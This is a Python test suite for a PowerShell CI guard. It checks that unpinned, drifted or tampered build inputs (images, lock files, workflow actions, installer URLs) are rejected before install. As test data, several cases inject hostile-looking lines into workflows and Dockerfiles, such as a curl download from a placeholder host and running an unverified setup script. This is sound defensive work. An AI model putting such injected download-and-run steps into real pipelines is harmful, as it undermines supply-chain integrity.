"""Subprocess evidence for actual input rejection and native exit propagation."""

import json
import os
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[2]
SHELL = "powershell.exe" if os.name == "nt" else "pwsh"


@pytest.fixture
def checkout(tmp_path):
    for relative in (
        "ops/check.ps1",
        "package.json",
        "apps/web/package.json",
        ".npmrc",
        "pnpm-workspace.yaml",
        "pnpm-lock.yaml",
        "requirements.in",
        "requirements.lock",
        "vendor/wheels/http_ece-1.2.1-py2.py3-none-any.whl",
        "vendor/wheels/http-ece-LICENSE.txt",
        "tests/fixtures/b22-pdf-qa-lock.txt",
        "apps/web/Dockerfile",
        "apps/api/Dockerfile",
        "compose.yaml",
        "compose.compat.yaml",
        ".github/workflows/foundation.yml",
        ".github/workflows/fast-feedback.yml",
        "tests/integration/test_auth_mail.py",
        "tests/integration/test_tenant_isolation.py",
        "tests/integration/test_identity_persistence.py",
        "tests/integration/test_evidence_persistence.py",
        "tests/integration/test_patient_persistence.py",
    ):
        target = tmp_path / relative
        target.parent.mkdir(parents=True, exist_ok=True)
        shutil.copyfile(ROOT / relative, target)
    return tmp_path


def _check(checkout, mode="inputs", env=None, stdin=None):
    if env is None:
        env = {
            **os.environ,
            "PATH": str(Path(sys.executable).parent) + os.pathsep + os.environ["PATH"],
        }
    return subprocess.run(
        [SHELL, "-NoProfile", "-File", str(checkout / "ops/check.ps1"), mode],
        check=False,
        cwd=checkout,
        env=env,
        capture_output=True,
        text=True,
        input=stdin,
        timeout=45,
    )


@pytest.mark.parametrize(
    "check,mode,selector",
    [
        ("browser-diagnostic", "full", "wave5-us4"),
        ("browser-diagnostic", "postgres-diagnostic", "wave5-us4"),
        ("integration", "browser-diagnostic", "wave5-us4"),
        ("integration-diagnostic", "postgres-diagnostic", "wave5-us4"),
        ("compat-diagnostic", "compat-diagnostic", "wave5-us4"),
    ],
)
def test_browser_diagnostic_controller_rejects_inconsistent_modes(
    checkout, check, mode, selector
):
    completed = _check(
        checkout,
        check,
        {
            **os.environ,
            "CP_FOUNDATION_MODE": mode,
            "CP_BROWSER_DIAGNOSTIC": selector,
        },
    )
    assert completed.returncode != 0
    assert "inconsistent browser diagnostic invocation" in (
        completed.stdout + completed.stderr
    )


@pytest.mark.parametrize("version", ["^15.5.28", "15.5.29"])
def test_floating_or_unapproved_manifest_is_rejected_before_install(checkout, version):
    manifest = checkout / "apps/web/package.json"
    package = json.loads(manifest.read_text())
    package["dependencies"]["next"] = version
    manifest.write_text(json.dumps(package))
    completed = _check(checkout)
    assert completed.returncode != 0
    assert "approved manifest pins" in completed.stdout + completed.stderr


def test_floating_image_is_rejected_before_docker(checkout):
    compose = checkout / "compose.yaml"
    compose.write_text(
        compose.read_text().replace(
            "postgres:17.11-bookworm@sha256:858bb5e98eed02eb8cafbcdc007f9a65d1b613972028944a8ec2133ccaf80d27",
            "postgres:latest",
        )
    )
    completed = _check(checkout)
    assert completed.returncode != 0
    assert "approved image references" in completed.stdout + completed.stderr


def test_compat_compose_drift_is_rejected_before_docker(checkout):
    compat = checkout / "compose.compat.yaml"
    compat.write_bytes(compat.read_bytes() + b"\n# synthetic unreviewed change\n")
    completed = _check(checkout)
    assert completed.returncode != 0
    assert (
        "compose.compat.yaml executable input drift"
        in completed.stdout + completed.stderr
    )


@pytest.mark.parametrize("filename", ["pnpm-lock.yaml", "requirements.lock"])
def test_inconsistent_lock_is_rejected_without_regeneration(checkout, filename):
    lock = checkout / filename
    lock.write_bytes(lock.read_bytes() + b"\n# isolated synthetic drift\n")
    before = lock.read_bytes()
    completed = _check(checkout)
    assert completed.returncode != 0
    assert filename + " drift" in completed.stdout + completed.stderr
    assert lock.read_bytes() == before


def test_local_wheel_drift_is_rejected(checkout):
    wheel = checkout / "vendor/wheels/http_ece-1.2.1-py2.py3-none-any.whl"
    wheel.write_bytes(wheel.read_bytes() + b"synthetic drift")
    completed = _check(checkout)
    assert completed.returncode != 0
    assert "approved local wheel digest" in completed.stdout + completed.stderr


def _native_stub(checkout, name, body):
    directory = checkout / "stub-bin"
    directory.mkdir(exist_ok=True)
    script = directory / (name + ".cmd" if os.name == "nt" else name)
    script.write_text(("@echo off\n" if os.name == "nt" else "#!/bin/sh\n") + body)
    script.chmod(0o755)
    return {
        **os.environ,
        "PATH": os.pathsep.join(
            (str(directory), str(Path(sys.executable).parent), os.environ["PATH"])
        ),
    }


def test_missing_f07_suite_fails_before_docker(checkout):
    suite = checkout / "tests/integration/test_auth_mail.py"
    assert suite.is_file()
    suite.unlink()
    marker = checkout / "docker-was-called"
    env = _native_stub(checkout, "docker", f'echo called > "{marker}"\nexit 1\n')
    completed = _check(checkout, "integration", env)
    assert completed.returncode != 0
    assert (
        "Missing required F-07 integration test" in completed.stdout + completed.stderr
    )
    assert not marker.exists()


def test_missing_d01_suite_fails_before_docker(checkout):
    suite = checkout / "tests/integration/test_tenant_isolation.py"
    suite.unlink()
    completed = _check(checkout, "integration")
    assert completed.returncode != 0
    assert (
        "Missing required D-01 integration test" in completed.stdout + completed.stderr
    )


def test_missing_d09_suite_fails_before_docker(checkout):
    suite = checkout / "tests/integration/test_evidence_persistence.py"
    suite.unlink()
    completed = _check(checkout, "integration")
    assert completed.returncode != 0
    assert (
        "Missing required D-09 integration test" in completed.stdout + completed.stderr
    )


def test_missing_d03_suite_fails_before_docker(checkout):
    suite = checkout / "tests/integration/test_patient_persistence.py"
    suite.unlink()
    completed = _check(checkout, "integration")
    assert completed.returncode != 0
    assert (
        "Missing required D-03 integration test" in completed.stdout + completed.stderr
    )


def test_runtime_version_mismatch_is_rejected(checkout):
    env = _native_stub(checkout, "node", "echo v0.0.0\nexit 0\n")
    completed = _check(checkout, env=env)
    assert completed.returncode != 0
    assert "Unapproved Node version" in completed.stdout + completed.stderr


@pytest.mark.parametrize("line_ending", [b"\n", b"\r\n"])
def test_fast_feedback_fingerprint_accepts_canonical_line_endings(
    checkout, line_ending
):
    workflow = checkout / ".github/workflows/fast-feedback.yml"
    canonical = workflow.read_bytes().replace(b"\r\n", b"\n")
    workflow.write_bytes(canonical.replace(b"\n", line_ending))
    env = _native_stub(checkout, "node", "echo v0.0.0\nexit 0\n")
    completed = _check(checkout, env=env)
    assert completed.returncode != 0
    # Reaching the Node guard proves the workflow fingerprint passed without installing.
    assert "Unapproved Node version" in completed.stdout + completed.stderr


def test_native_failure_becomes_runner_failure(checkout):
    env = _native_stub(checkout, "python", "exit 23\n")
    completed = _check(checkout, "unit", env)
    assert completed.returncode != 0
    assert "exit 23" in completed.stdout + completed.stderr


@pytest.mark.skipif(sys.platform != "linux", reason="Controller requires Linux CI")
@pytest.mark.parametrize(
    ("mode", "status"), [("compat-diagnostic", 0), ("compat-full", 23)]
)
def test_large_bash_controller_preserves_stdin_exit_and_cleanup(checkout, mode, status):
    controller = checkout / "ops/check.ps1"
    source = controller.read_text()
    start = source.index("$compatScript = @'\n") + len("$compatScript = @'\n")
    end = source.index("\n'@", start)
    probe = (
        "set -euo pipefail\n"
        + ("# " + "x" * 1022 + "\n") * 160
        + 'trap \'printf "controller-cleanup=%s\\n" "$?"\' EXIT\n'
        + 'test "$#" -eq 1\n'
        + f'test "$1" = {mode}\n'
        + 'test "$(stat -c %a "$0")" = 600\n'
        + "if grep -q $'\\r' \"$0\"; then exit 42; fi\n"
        + "IFS= read -r message\n"
        + 'test "$message" = "synthetic stdin"\n'
        + 'printf "controller-path=%s\\n" "$0"\n'
        + f"bash -c 'exit {status}'\n"
        + "echo controller-completed\n"
    )
    assert len(probe.encode()) > 128 * 1024
    controller.write_bytes(
        (source[:start] + probe + source[end:]).replace("\n", "\r\n").encode()
    )
    temporary = checkout / "private script temp"
    temporary.mkdir()
    env = {
        **os.environ,
        "CI": "true",
        "RUNNER_OS": "Linux",
        "CP_CI_PROJECT": "carepulse-ci-123-1",
        "COMPOSE_PROJECT_NAME": "carepulse-ci-123-1",
        "CP_FOUNDATION_MODE": "",
        "CP_BROWSER_DIAGNOSTIC": "",
        "TMPDIR": str(temporary),
    }
    completed = _check(checkout, mode, env, stdin="synthetic stdin\n")
    output = completed.stdout + completed.stderr
    assert f"controller-cleanup={status}" in output, output
    assert ("controller-completed" in output) == (status == 0)
    assert completed.returncode == (1 if status else 0)
    if status:
        assert f"Compatibility verification failed (exit {status})" in output
    paths = [
        line.removeprefix("controller-path=")
        for line in completed.stdout.splitlines()
        if line.startswith("controller-path=")
    ]
    assert len(paths) == 1
    script = Path(paths[0])
    assert script.parent == temporary
    assert not script.exists()
    assert not list(temporary.iterdir())


def test_peer_validation_cannot_be_disabled(checkout):
    npmrc = checkout / ".npmrc"
    npmrc.write_text(
        npmrc.read_text().replace(
            "strict-peer-dependencies=true", "strict-peer-dependencies=false"
        )
    )
    completed = _check(checkout)
    assert completed.returncode != 0
    assert "strict engines/peers" in completed.stdout + completed.stderr


@pytest.mark.parametrize(
    ("filename", "original", "replacement"),
    [
        (
            "apps/api/Dockerfile",
            "python:3.13.16-slim-bookworm@sha256:73aa5faee130c60da030e105ec971ccf57473fbd22ce73bd6fc9ba99a40b838d",
            "python:latest",
        ),
        (
            "apps/web/Dockerfile",
            "node:24.22.1-bookworm-slim@sha256:55fb5f5a527ea2c5c4a95f963e48ef90aa38c7b346054fdc8ee9957a2b55d205",
            "node:latest",
        ),
        (
            ".github/workflows/foundation.yml",
            "docker-compose-plugin=5.6.1-1~ubuntu.24.04~noble",
            "docker-compose-plugin=5.6.2-1~ubuntu.24.04~noble",
        ),
        (
            ".github/workflows/foundation.yml",
            "docker-ce=5:29.9.2-1~ubuntu.24.04~noble",
            "docker-ce",
        ),
        (
            ".github/workflows/foundation.yml",
            "containerd.io=2.4.2-3~ubuntu.24.04~noble",
            "containerd.io=latest",
        ),
        (
            ".github/workflows/foundation.yml",
            "docker-buildx-plugin=0.38.1-1~ubuntu.24.04~noble",
            "docker-buildx-plugin=latest",
        ),
        (
            ".github/workflows/foundation.yml",
            "releases/download/v7.6.7/powershell-7.6.7-linux-x64.tar.gz",
            "releases/download/v7.6.8/powershell-7.6.8-linux-x64.tar.gz",
        ),
        (
            ".github/workflows/foundation.yml",
            "d6f5f504043400592e9dcf368ba262c64d998608646cc22281b5a75beecbc872",
            "0" * 64,
        ),
        (
            ".github/workflows/foundation.yml",
            "releases/download/3.13.16-36805956071/python-3.13.16-linux-24.04-x64.tar.gz",
            "releases/download/3.13.16-latest/python-3.13.16-linux-24.04-x64.tar.gz",
        ),
        (
            ".github/workflows/foundation.yml",
            "foundation-ubuntu24-x64-python3.13.16-pip26.2.2-${{ hashFiles('requirements.lock') }}",
            "foundation-python-unkeyed",
        ),
        (
            ".github/workflows/foundation.yml",
            'export LD_LIBRARY_PATH="$RUNNER_TEMP/python-3.13.16/lib${LD_LIBRARY_PATH:+:$LD_LIBRARY_PATH}"',
            'export LD_LIBRARY_PATH="/tmp/unverified"',
        ),
        (
            ".github/workflows/foundation.yml",
            "foundation-ubuntu24-x64-node24.22.1-pnpm10.34.7-${{ hashFiles('pnpm-lock.yaml') }}",
            "foundation-pnpm-unkeyed",
        ),
        (
            ".github/workflows/foundation.yml",
            "node-v24.22.1-linux-x64.tar.xz",
            "node-v24.22.2-linux-x64.tar.xz",
        ),
        (
            ".github/workflows/foundation.yml",
            'test "$(docker compose version --short)" = 5.6.1',
            'test "$(docker compose version --short)" = 5.6.2',
        ),
        (
            ".github/workflows/foundation.yml",
            "pnpm@10.34.7",
            "pnpm@latest",
        ),
        (
            ".github/workflows/foundation.yml",
            "#sha256=fd7f4dfa8190e014013b9f08f3e973f4e4c26ffd179a204895533a7254813a70",
            "",
        ),
        (
            ".github/workflows/fast-feedback.yml",
            "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
            "actions/checkout@main",
        ),
        (
            ".github/workflows/fast-feedback.yml",
            "releases/download/v7.6.7/powershell-7.6.7-linux-x64.tar.gz",
            "releases/download/v7.6.8/powershell-7.6.8-linux-x64.tar.gz",
        ),
        (
            ".github/workflows/fast-feedback.yml",
            "d6f5f504043400592e9dcf368ba262c64d998608646cc22281b5a75beecbc872",
            "0" * 64,
        ),
        (
            ".github/workflows/fast-feedback.yml",
            "#sha256=fd7f4dfa8190e014013b9f08f3e973f4e4c26ffd179a204895533a7254813a70",
            "",
        ),
        (
            ".github/workflows/fast-feedback.yml",
            "node-v24.22.1-linux-x64.tar.xz",
            "node-v24.22.2-linux-x64.tar.xz",
        ),
        (
            ".github/workflows/fast-feedback.yml",
            "pnpm@10.34.7",
            "pnpm@latest",
        ),
        (
            ".github/workflows/fast-feedback.yml",
            "foundation-ubuntu24-x64-python3.13.16-pip26.2.2-${{ hashFiles('requirements.lock') }}",
            "foundation-python-unkeyed",
        ),
        (
            ".github/workflows/fast-feedback.yml",
            "foundation-ubuntu24-x64-node24.22.1-pnpm10.34.7-${{ hashFiles('pnpm-lock.yaml') }}",
            "foundation-pnpm-unkeyed",
        ),
        (
            ".github/workflows/fast-feedback.yml",
            "if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }",
            "if ($LASTEXITCODE -ne 0) { exit 0 }",
        ),
        (
            "apps/api/Dockerfile",
            "#sha256=fd7f4dfa8190e014013b9f08f3e973f4e4c26ffd179a204895533a7254813a70",
            "",
        ),
        (
            "apps/api/Dockerfile",
            "assert pip.__version__ == '26.2.2'",
            "assert pip.__version__ == '26.2.1'",
        ),
        (
            "apps/web/Dockerfile",
            "pnpm@10.34.7",
            "pnpm@latest",
        ),
        (
            "apps/web/Dockerfile",
            "pnpm install --frozen-lockfile",
            "pnpm install",
        ),
    ],
)
def test_ci_tool_and_installer_drift_is_rejected_before_install(
    checkout, filename, original, replacement
):
    target = checkout / filename
    content = target.read_text()
    assert original in content
    target.write_text(content.replace(original, replacement, 1))
    completed = _check(checkout)
    assert completed.returncode != 0
    assert filename + " executable input drift" in completed.stdout + completed.stderr


@pytest.mark.parametrize(
    ("hash_line", "extract_line"),
    [
        (
            (
                'echo "6896f9e3a6b0a354bf470835a96da76d2f801cd50dcf047ad7c4563bf93bf431'
                '  $RUNNER_TEMP/pwsh.tar.gz" | sha256sum -c -'
            ),
            'tar -xzf "$RUNNER_TEMP/pwsh.tar.gz" -C "$RUNNER_TEMP/pwsh"',
        ),
        (
            (
                'echo "d6f5f504043400592e9dcf368ba262c64d998608646cc22281b5a75beecbc872'
                '  $archive" | sha256sum -c -'
            ),
            'tar -xzf "$archive" -C "$RUNNER_TEMP/python-3.13.16"',
        ),
    ],
)
def test_ci_archive_must_be_verified_before_extraction(
    checkout, hash_line, extract_line
):
    workflow = checkout / ".github/workflows/foundation.yml"
    content = workflow.read_text()
    assert hash_line in content and extract_line in content
    workflow.write_text(
        content.replace(hash_line, "ARCHIVE_HASH_PLACEHOLDER", 1)
        .replace(extract_line, hash_line, 1)
        .replace("ARCHIVE_HASH_PLACEHOLDER", extract_line, 1)
    )
    completed = _check(checkout)
    assert completed.returncode != 0
    assert ".github/workflows/foundation.yml executable input drift" in (
        completed.stdout + completed.stderr
    )


def test_commented_checkout_pin_cannot_hide_unapproved_action(checkout):
    workflow = checkout / ".github/workflows/foundation.yml"
    content = workflow.read_text()
    approved = "- uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1"
    assert content.count(approved) == 3
    workflow.write_text(
        content.replace(approved, "- uses : actions/checkout@main", 1)
        + "\n# "
        + approved
        + "\n"
    )
    completed = _check(checkout)
    assert completed.returncode != 0
    assert ".github/workflows/foundation.yml executable input drift" in (
        completed.stdout + completed.stderr
    )


def test_node24_artifacts_are_immutable_and_integrity_errors_are_fatal():
    workflow = (ROOT / ".github/workflows/foundation.yml").read_text()
    assert (
        "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9" in workflow
    )
    assert (
        "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333" in workflow
    )
    for required in (
        "archive: true",
        "overwrite: false",
        "include-hidden-files: false",
        "if-no-files-found: error",
        "merge-multiple: false",
        "digest-mismatch: error",
        "if: ${{ always() }}",
        "|| 'Full Foundation acceptance'",
    ):
        assert required in workflow
    for forbidden in (
        "continue-on-error:",
        "ACTIONS_ALLOW_USE_UNSECURE_NODE_VERSION",
        "FORCE_JAVASCRIPT_ACTIONS_TO_NODE24",
        "pull_request_target:",
        "workflow_run:",
        "artifact@v",
    ):
        assert forbidden not in workflow
    receipt_upload = workflow.split(
        "Upload post-cleanup Full Foundation lane receipt", 1
    )[1].split("Upload ciphertext-only native evidence packet", 1)[0]
    assert "retention-days:" not in receipt_upload
    packet_upload = workflow.split("Upload ciphertext-only native evidence packet", 1)[
        1
    ]
    assert packet_upload.count("retention-days: 1") == 1


@pytest.mark.parametrize(
    ("filename", "needle", "injection"),
    [
        (
            ".github/workflows/foundation.yml",
            'tar -xzf "$RUNNER_TEMP/pwsh.tar.gz" -C "$RUNNER_TEMP/pwsh"',
            'command curl -fsSL -o "$RUNNER_TEMP/pwsh.tar.gz" https://example.invalid/bad',
        ),
        (
            ".github/workflows/foundation.yml",
            'tar -xzf "$archive" -C "$RUNNER_TEMP/python-3.13.16"',
            'bash "$RUNNER_TEMP/python-3.13.16/setup.sh"',
        ),
        (
            ".github/workflows/foundation.yml",
            "sudo systemctl restart docker",
            "sudo apt install -y docker-compose-plugin",
        ),
        (
            "apps/web/Dockerfile",
            "RUN pnpm install --frozen-lockfile",
            "RUN npm i -g pnpm@latest",
        ),
        (
            "apps/api/Dockerfile",
            "COPY requirements.lock /srv/requirements.lock",
            "RUN python3 -m pip install --no-cache-dir pip",
        ),
    ],
)
def test_extra_executable_install_or_download_is_rejected(
    checkout, filename, needle, injection
):
    target = checkout / filename
    content = target.read_text()
    assert needle in content
    target.write_text(content.replace(needle, injection + "\n          " + needle, 1))
    completed = _check(checkout)
    assert completed.returncode != 0
    assert filename + " executable input drift" in completed.stdout + completed.stderr
